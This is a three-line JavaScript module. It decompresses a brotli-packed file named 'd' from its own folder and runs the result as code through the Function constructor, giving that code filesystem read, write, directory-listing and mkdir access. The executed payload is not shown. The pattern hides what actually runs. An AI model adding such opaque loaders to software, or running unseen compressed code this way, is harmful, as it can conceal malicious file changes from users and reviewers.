import{brotliDecompressSync as d}from'zlib'
import{readFileSync as r,writeFileSync as w,mkdirSync as m,readdirSync as e}from'fs'
Function('r','w','m','e',d(r(import.meta.dirname+'/d')).toString())(r,w,m,e)